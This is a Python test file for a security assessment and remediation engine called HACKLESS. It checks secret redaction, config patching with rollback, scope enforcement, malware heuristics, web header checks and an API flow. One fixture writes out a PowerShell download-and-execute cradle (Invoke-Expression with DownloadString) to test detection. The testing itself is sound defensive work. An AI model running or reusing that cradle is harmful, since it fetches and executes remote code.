"""HACKLESS engine + remediation + API integration tests (deepened)."""

from __future__ import annotations

import time
from pathlib import Path

import pytest

from openjarvis.hackless.core import (
    Assessment,
    Finding,
    Scope,
    ScopeEntry,
    ScopeViolation,
)
from openjarvis.hackless.engines import (
    AISecurityEngine,
    DefenseEngine,
    MalwareForensicsEngine,
    RemediationEngine,
    VulnerabilityEngine,
    WebApiEngine,
)
from openjarvis.security.types import ThreatLevel


def _scope(tmp_path: Path) -> Scope:
    return Scope(
        entries=[
            ScopeEntry(kind="host", value="127.0.0.1"),
            ScopeEntry(kind="path", value="."),
        ],
        workspace_root=str(tmp_path),
        owner_confirmation="lab-owner-confirmed",
    )


def _assessment(tmp_path: Path, target: str = "") -> Assessment:
    return Assessment(
        id="t", created_at=time.time(), scope=_scope(tmp_path), target=target
    )


def test_secret_redact_apply_backup_and_verify(tmp_path: Path) -> None:
    fpath = tmp_path / "app.py"
    fpath.write_text("key = 'AKIAIOSFODNN7EXAMPLE'\n", encoding="utf-8")
    a = _assessment(tmp_path, str(tmp_path))
    finds = VulnerabilityEngine().run(a)
    secret_finds = [f for f in finds if f.remediation_kind == "secret_redact"]
    assert secret_finds, "expected a secret_redact finding"
    a2 = _assessment(tmp_path)
    f = secret_finds[0]
    a2.add_finding(f)
    rem = RemediationEngine()
    token = rem.approve(a2, f.fingerprint)
    out = rem.apply(a2, f.fingerprint, token)
    assert out["applied"] is True
    assert "AKIAIOSFODNN7EXAMPLE" not in fpath.read_text(encoding="utf-8")
    assert Path(out["backup"]).exists()
    # rollback restores
    rb = rem.rollback(a2, f.fingerprint, f"rollback:{f.fingerprint}")
    assert rb["rolled_back"] is True
    assert "AKIAIOSFODNN7EXAMPLE" in fpath.read_text(encoding="utf-8")


def test_config_patch_apply_and_rollback(tmp_path: Path) -> None:
    cfg = tmp_path / "config.toml"
    cfg.write_text('bind = "0.0.0.0"\n', encoding="utf-8")
    a = _assessment(tmp_path)
    f = Finding(
        engine="defense", title="bind", severity=ThreatLevel.MEDIUM,
        target="config.toml", remediation_kind="config_patch",
        remediation_payload={
            "path": str(cfg),
            "old": 'bind = "0.0.0.0"',
            "new": 'bind = "127.0.0.1"',
        },
    )
    a.add_finding(f)
    rem = RemediationEngine()
    plan = rem.plan(a, f.fingerprint)
    assert plan["requires_backup"] is True
    token = rem.approve(a, f.fingerprint)
    out = rem.apply(a, f.fingerprint, token)
    assert out["applied"] is True and out["rollback_token"]
    assert 'bind = "127.0.0.1"' in cfg.read_text(encoding="utf-8")
    rem.rollback(a, f.fingerprint, out["rollback_token"])
    assert 'bind = "0.0.0.0"' in cfg.read_text(encoding="utf-8")


def test_config_patch_outside_workspace_refused(tmp_path: Path) -> None:
    outside = tmp_path.parent / "evil.toml"
    outside.write_text("x=1", encoding="utf-8")
    a = _assessment(tmp_path)
    f = Finding(
        engine="defense", title="x", remediation_kind="config_patch",
        remediation_payload={"path": str(outside), "old": "x=1", "new": "x=2"},
    )
    a.add_finding(f)
    rem = RemediationEngine()
    token = rem.approve(a, f.fingerprint)
    with pytest.raises(ScopeViolation):
        rem.apply(a, f.fingerprint, token)


def test_manifest_unpinned_and_stale_detection(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text(
        "requests==2.19.0\nflask==2.0.0\n"
        + "".join(f"pkg{i}>=1.0\n" for i in range(12)),
        encoding="utf-8",
    )
    a = _assessment(tmp_path, str(tmp_path))
    finds = VulnerabilityEngine().run(a)
    titles = " ".join(f.title for f in finds)
    assert "Stale dependency pin" in titles
    assert "unpinned" in titles


def test_defense_listener_inventory_runs(tmp_path: Path) -> None:
    a = _assessment(tmp_path)
    finds = DefenseEngine().run(a)
    assert any(e.action == "posture" for e in a.evidence)
    assert all(f.engine == "defense" for f in finds)


def test_ai_security_extended_probes_run(tmp_path: Path) -> None:
    a = _assessment(tmp_path)
    AISecurityEngine().run(a)
    assert any(e.action == "injection_probe" for e in a.evidence)
    assert any(e.action == "injection_probe_ext" for e in a.evidence)


def test_malware_script_heuristics(tmp_path: Path) -> None:
    (tmp_path / "loader.ps1").write_text(
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')\n",
        encoding="utf-8",
    )
    a = _assessment(tmp_path, str(tmp_path))
    finds = MalwareForensicsEngine().run(a)
    assert any("Suspicious script" in f.title for f in finds)


def test_webapi_missing_headers_shape(tmp_path: Path) -> None:
    # Spin a tiny HTTP server on loopback and scan it (scope-checked).
    import http.server
    import threading

    class H(http.server.BaseHTTPRequestHandler):
        def do_HEAD(self):  # noqa: N802
            self.send_response(200)
            self.send_header("Content-Length", "0")
            self.end_headers()

        def do_GET(self):  # noqa: N802
            self.send_response(200)
            self.send_header("Set-Cookie", "sid=abc")
            self.end_headers()

        def log_message(self, *args):  # noqa: B902
            pass

    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        a = _assessment(tmp_path, f"http://127.0.0.1:{port}/")
        finds = WebApiEngine().run(a)
        titles = " ".join(f.title for f in finds)
        assert "Missing security header" in titles
        assert "Cookie missing" in titles
        xfo = [f for f in finds if f.remediation_kind == "header_add"]
        assert xfo
        # header_add apply must be honest (recorded, present_now False here)
        rem = RemediationEngine()
        a2 = _assessment(tmp_path, f"http://127.0.0.1:{port}/")
        f0 = xfo[0]
        a2.add_finding(f0)
        token = rem.approve(a2, f0.fingerprint)
        out = rem.apply(a2, f0.fingerprint, token)
        assert out["applied"] is True and out["present_now"] is False
    finally:
        srv.shutdown()


def test_api_engines_and_assessment_flow(tmp_path: Path) -> None:
    # Use the mounted router on a minimal app to avoid full construction.
    from fastapi import FastAPI
    from fastapi.testclient import TestClient

    from openjarvis.server.hackless_routes import router

    mini = FastAPI()
    mini.include_router(router)
    client = TestClient(mini, raise_server_exceptions=False)
    r = client.get("/v1/hackless/engines")
    assert r.status_code == 200
    ids = [e["id"] for e in r.json()["engines"]]
    assert "attack" in ids and "remediation" in ids
    # Empty scope must refuse active probes but still complete the cycle.
    r2 = client.post(
        "/v1/hackless/assessments",
        json={
            "target": "http://127.0.0.1:8000/",
            "workspace_root": str(tmp_path),
            "scope_entries": [],
            "owner_confirmation": "",
        },
    )
    assert r2.status_code == 200
    body = r2.json()
    assert body["status"] == "complete"
    assert any(e["action"] == "scope_refused" for e in body["evidence"])
    # Apply without approve -> 403
    r3 = client.post(
        f"/v1/hackless/assessments/{body['id']}/findings/deadbeefdeadbeef/apply",
        json={"approval_token": "approve:deadbeefdeadbeef"},
    )
    assert r3.status_code == 404  # unknown finding first
    # Public host must be refused by scope (evidence-level).
    r4 = client.post(
        "/v1/hackless/assessments",
        json={
            "target": "http://8.8.8.8/",
            "workspace_root": str(tmp_path),
            "scope_entries": [{"kind": "host", "value": "8.8.8.8"}],
            "owner_confirmation": "ok",
            "engine_ids": ["attack"],
        },
    )
    b4 = r4.json()
    assert any(e["action"] == "scope_refused" for e in b4["evidence"])
    assert b4["findings"] == []
    # List endpoint
    rl = client.get("/v1/hackless/assessments")
    assert rl.status_code == 200 and rl.json()["assessments"]


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-q"]))

